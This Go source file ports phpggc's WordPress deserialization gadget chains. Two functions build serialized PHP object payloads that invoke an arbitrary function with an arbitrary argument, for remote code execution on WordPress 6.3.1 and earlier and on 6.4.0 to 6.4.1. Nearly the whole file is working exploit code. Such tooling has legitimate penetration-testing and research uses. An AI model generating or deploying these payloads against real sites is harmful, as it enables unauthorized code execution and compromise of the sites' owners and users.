package php

// This file ports the gadget chains in phpggc/gadgetchains/WordPress/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// WordPressRCE1 builds the WordPress <= 6.3.1 chain by cfreal:
// WP_Theme::__toString fires WP_Block_List iteration which triggers
// Requests Session through nested WP_Theme parent + Hooks. The
// final hook callback invokes function(parameter). Vector: __toString.
func WordPressRCE1(function, parameter string) []byte {
	innerHooks := Object(
		phpClass("WordPress.RequestsHooks"),
		Pub(phpProp("hooks"), ArrayOf(Entry(Str(phpLiteral("http://p:0/Name")), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), Str(function)))),
		)))),
	)
	outerHooks := Object(
		phpClass("WordPress.RequestsHooks"),
		Pub(phpProp("hooks"), ArrayOf(Entry(Str(phpLiteral("requests.before_request")), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), ArrayOf(
				Entry(Int(0), innerHooks),
				Entry(Int(1), Str(phpFunc("dispatch"))),
			)))),
		)))),
	)
	session := Object(
		phpClass("WordPress.RequestsSession"),
		Pub(phpProp("url"), Str(phpLiteral("http://p:0"))),
		Pub(phpProp("headers"), ArrayOf(Entry(Int(0), Str(parameter)))),
		Pub(phpProp("options"), ArrayOf(Entry(Str(phpProp("hooks")), outerHooks))),
	)
	innerTheme := Object(
		phpClass("WordPress.Theme"),
		Pub(phpProp("headers"), Null()),
		Pub(phpProp("parent"), session),
	)
	registry := Object(
		phpClass("WordPress.BlockTypeRegistry"),
		Pub(phpProp("registered_block_types"), innerTheme),
	)
	blockList := Object(
		phpClass("WordPress.BlockList"),
		Pub(phpProp("blocks"), ArrayOf(Entry(Str(phpLiteral("Name")), ArrayOf(
			Entry(Str(phpProp("blockName")), Str(phpLiteral("Parent Theme"))),
		)))),
		Pub(phpProp("registry"), registry),
	)

	return Dump(Object(
		phpClass("WordPress.Theme"),
		Pub(phpProp("headers"), blockList),
		Pub(phpProp("parent"), Null()),
	))
}

// WordPressRCE2 builds the WordPress 6.4.0-6.4.1 chain by yhk:
// WP_HTML_Token::__destruct fires the on_destroy callback with
// bookmark_name as argument. Vector: __destruct.
func WordPressRCE2(function, parameter string) []byte {
	return Dump(Object(
		phpClass("WordPress.HTMLToken"),
		Pub(phpProp("bookmark_name"), Str(parameter)),
		Pub(phpProp("on_destroy"), Str(function)),
	))
}
